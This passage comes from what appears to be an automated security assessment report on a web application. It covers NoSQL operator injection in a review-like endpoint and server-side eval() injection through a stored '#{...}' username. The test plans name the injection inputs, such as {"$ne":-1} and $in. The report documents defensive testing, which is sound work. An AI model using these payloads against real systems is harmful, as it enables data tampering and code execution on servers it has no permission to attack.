A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: req.body.id passed unchanged into findOne/update filters; a NoSQL operator like {"$ne":-1} matches
    an arbitrary review and increments its likesCount, unlike a non-matching literal id.
- step: 15
  path: /rest/products/reviews
  hypothesis: req.body.id passed unchanged into findOne/update filters; a NoSQL operator like $in matches an arbitrary
    review and increments its likesCount, unlike a non-matching literal id. Using the second review (not yet liked
    by account-1) avoids the already-liked 403 collision seen with the first review.
- step: 21
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unchanged into findOne/update filters; a non-matching literal id returns 404,
    but {"$ne":-1} matches an arbitrary review (one account-1 has not yet liked) and increments its likesCount.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/products/2/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'true #1' was refused (HTTP 403)
Experiment without proof: the controls stopped at step 18, where control 'true #1' was refused (HTTP 403)
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 9
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 45
  path: /profile
  hypothesis: 'Username field stored as #{code} is evaluated with eval() server-side when GET /profile is rendered,
    allowing arbitrary JS arithmetic execution as proof of code execution.'
```

**Other observations** (not verified)

```text
Concluded by the Verifier: confirmed from steps 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 65; the test ended without a verdict from the test agent (step budget exhausted without a verdict).
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Needs-attention after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png`.

```text
Two correction rounds reached; unresolved issues remain.

Open issues:
- T-050: The composed HTTP proof image (image_index 1) only shows the baseline (step 46) and attack (step 48) POST requests and their 302 redirect responses; it never shows the GET /profile responses (steps 49, 51, 53) that actually contain the eva…
- T-050: The composed_presentation metadata says 'composed_by: test-agent', but the text embedded in the image panel itself states 'Composed by the Verifier: the test agent composed no presentation.' This is an internal contradiction about who prod…
- T-050: The image's own 'Why this proves it' and 'All steps' summary groups steps 48/52/58/62 together as '302, the same answer' without stating the differing numeric outcomes, even though the surrounding text panel explicitly distinguishes the th…
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 40
  path: /profile
  hypothesis: 'username field is eval''d server-side when matching #{...}; a JS expression stored via POST /profile
    is executed and reflected in GET /profile, proving code-evaluation injection'
```

**Test agent's explanation** (not proof)

```text
Server-side template/code evaluation confirmed: username containing #{...} is passed to eval() in routes/userProfile.ts and the computed result is reflected in the profile page. Boolean controls with two independent true/false JS expression pairs produced response-length classes matching the expected arithmetic results (true expressions -> length 5136, false expressions -> length 5132, baseline 5128), consistently across two repetitions, proving attacker-controlled code evaluation via the username field.
```

**Other observations** (not verified)

```text
Control-character probe (steps 7-38) did not raise an engine error, so proof relied on the arithmetic expression_template differential instead.
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-input-compiled-as-template-source-http-2.png`.

```text
The remaining issues concern what the Verifier renders itself; the test agent cannot change them, so no correction round was started.

Open issues:
- T-035: The overview panel's 'Also part of the proof, not shown here' list includes steps 42, 44, 45, and 46, but these same steps (baseline GET, true-condition outcome, false-condition attack, false-condition outcome) are explicitly displayed wit…
```

</details>
